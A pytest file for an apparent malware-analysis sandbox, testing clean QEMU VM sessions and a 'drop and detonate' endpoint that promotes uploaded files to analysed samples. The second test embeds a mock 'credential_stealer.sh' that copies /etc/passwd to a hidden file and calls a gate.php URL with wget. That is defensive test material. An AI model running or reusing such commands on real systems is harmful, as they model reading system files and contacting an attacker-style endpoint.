"""Wave 29 Tests: Interactive Clean-Room VM Boot (No Sample) & Mid-Session Drop/Detonate Promotion."""

from __future__ import annotations

import io
import shutil
import subprocess
import tempfile
from pathlib import Path
from unittest.mock import AsyncMock

import pytest
import pytest_asyncio
from httpx import ASGITransport, AsyncClient

from app.api.sessions import OS_BASE_IMAGES, set_manager
from app.hypervisor.models import OSProfile
from app.hypervisor.overlay import enforce_base_image_readonly
from app.hypervisor.session_manager import SessionManager
from app.main import app


@pytest_asyncio.fixture
async def clean_vm_test_env():
    """Isolated temp disk image and SessionManager for clean-room VM tests."""
    tmpdir = Path(tempfile.mkdtemp(prefix="malvim_wave29_cleanvm_"))
    base_img = tmpdir / "base_linux.qcow2"

    subprocess.run(
        ["qemu-img", "create", "-f", "qcow2", str(base_img), "50M"],
        check=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    enforce_base_image_readonly(base_img)

    orig_img = OS_BASE_IMAGES.get(OSProfile.LINUX_ALPINE)
    OS_BASE_IMAGES[OSProfile.LINUX_ALPINE] = base_img

    manager = SessionManager(sessions_dir=tmpdir / "sessions")
    manager.check_host_resources = lambda *args, **kwargs: (True, {"available_mb": 4096.0, "required_mb": 512.0})
    set_manager(manager)

    try:
        yield tmpdir, manager
    finally:
        await manager.shutdown_all()
        if orig_img is not None:
            OS_BASE_IMAGES[OSProfile.LINUX_ALPINE] = orig_img
        shutil.rmtree(tmpdir, ignore_errors=True)


@pytest.mark.asyncio
async def test_create_clean_interactive_vm_no_sample(clean_vm_test_env):
    """POST /api/v1/sessions boots an interactive VM without a sample and auto-sizes Alpine RAM to 512 MB."""
    _, manager = clean_vm_test_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        # Invalid OS profile must return 400
        bad_res = await client.post("/api/v1/sessions", json={"os_profile": "invalid_os_xyz"})
        assert bad_res.status_code == 400

        # Valid Alpine clean VM request without sample or explicit ram_mb
        res = await client.post(
            "/api/v1/sessions",
            json={"os_profile": "linux_alpine", "manual_stop": True, "enable_network": True},
        )
        assert res.status_code == 201
        data = res.json()

        sid = data["session_id"]
        assert sid
        assert data["os_profile"] == "linux_alpine"
        assert data["ram_mb"] == 512
        assert data["manual_stop"] is True
        assert data["sample_metadata"]["name"] == "clean_interactive_vm"

        sess = manager.get_session(sid)
        assert sess is not None
        assert sess.config.ram_mb == 512
        assert sess.config.sample_path is None
        assert sess.sample_name == "clean_interactive_vm"
        assert sess.status.sample_name == "clean_interactive_vm"

        await client.post(f"/api/v1/sessions/{sid}/terminate")


@pytest.mark.asyncio
async def test_mid_session_drop_and_auto_execute_static_promotion(clean_vm_test_env):
    """POST /api/v1/sessions/{id}/drop stages payloads or promotes clean VM metadata on auto_execute=True."""
    _, manager = clean_vm_test_env
    transport = ASGITransport(app=app)

    async with AsyncClient(transport=transport, base_url="http://test") as client:
        boot_res = await client.post("/api/v1/sessions", json={"os_profile": "linux_alpine"})
        assert boot_res.status_code == 201
        sid = boot_res.json()["session_id"]

        sess = manager.get_session(sid)
        assert sess is not None
        sess._virtio_reader = AsyncMock()
        sess._virtio_reader.send_command = AsyncMock(return_value=True)
        sess._virtio_reader.close = AsyncMock()

        # 1. Stage only (auto_execute=False) -> clean VM stays unpromoted
        decoy_bytes = b"#!/bin/sh\necho decoy\n"
        stage_res = await client.post(
            f"/api/v1/sessions/{sid}/drop",
            files={"file": ("decoy_note.sh", io.BytesIO(decoy_bytes), "text/x-sh")},
            data={"dest_path": "/root/Desktop/decoy_note.sh", "auto_execute": "false"},
        )
        assert stage_res.status_code == 200
        stage_json = stage_res.json()
        assert stage_json["delivered"] is True
        assert stage_json["dest_path"] == "/root/Desktop/decoy_note.sh"
        assert stage_json["auto_execute"] is False
        assert "sample_promoted" not in stage_json
        assert sess.sample_name == "clean_interactive_vm"

        # 2. Drop & Detonate Now (auto_execute=True) -> static analysis + sample metadata promoted
        stealer_bytes = (
            b"#!/bin/sh\n"
            b"cat /etc/passwd > /tmp/.dump\n"
            b"wget -q -O- http://192.168.100.2:8080/gate.php\n"
        )
        det_res = await client.post(
            f"/api/v1/sessions/{sid}/drop",
            files={"file": ("credential_stealer.sh", io.BytesIO(stealer_bytes), "text/x-sh")},
            data={"dest_path": "/root/Desktop/credential_stealer.sh", "auto_execute": "true"},
        )
        assert det_res.status_code == 200
        det_json = det_res.json()
        assert det_json["delivered"] is True
        assert det_json["auto_execute"] is True
        assert det_json["sample_promoted"] is True
        assert det_json["sample_metadata"]["name"] == "credential_stealer.sh"
        assert det_json["sample_metadata"]["hashes"]["sha256"]
        assert sess.sample_name == "credential_stealer.sh"
        assert sess.status.sample_name == "credential_stealer.sh"
        assert sess.static_result is not None

        await client.post(f"/api/v1/sessions/{sid}/terminate")
